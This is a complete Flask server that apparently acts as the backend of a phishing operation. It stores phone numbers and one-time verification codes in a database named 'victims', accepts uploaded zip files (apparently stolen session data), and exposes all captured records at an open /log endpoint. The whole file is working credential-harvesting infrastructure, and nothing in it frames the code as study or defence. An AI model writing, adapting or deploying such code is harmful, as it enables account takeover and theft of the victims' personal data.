from flask import Flask, request
import os, sqlite3, datetime

app = Flask(__name__, static_folder='.', static_url_path='')
os.makedirs("uploads", exist_ok=True)

def db():
    c = sqlite3.connect("victims.db")
    c.execute("CREATE TABLE IF NOT EXISTS v (id INTEGER PRIMARY KEY, phone TEXT, code TEXT, zip TEXT, ts TEXT)")
    return c

@app.route("/upload", methods=["POST"])
def upload():
    f = request.files["file"]
    n = datetime.datetime.now().strftime("%Y%m%d%H%M%S") + "_" + f.filename
    f.save(os.path.join("uploads", n))
    c = db()
    c.execute("INSERT INTO v (zip, ts) VALUES (?,?)", (n, str(datetime.datetime.now())))
    c.commit()
    c.close()
    return "ok"

@app.route("/code", methods=["POST"])
def code():
    c = db()
    c.execute("INSERT INTO v (phone, code, ts) VALUES (?,?,?)", (request.form.get("phone",""), request.form.get("code",""), str(datetime.datetime.now())))
    c.commit()
    c.close()
    return "ok"

@app.route("/log")
def log():
    c = db()
    r = c.execute("SELECT * FROM v").fetchall()
    c.close()
    return {"rows": r}

@app.route("/")
def index():
    return app.send_static_file("index.html")

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))
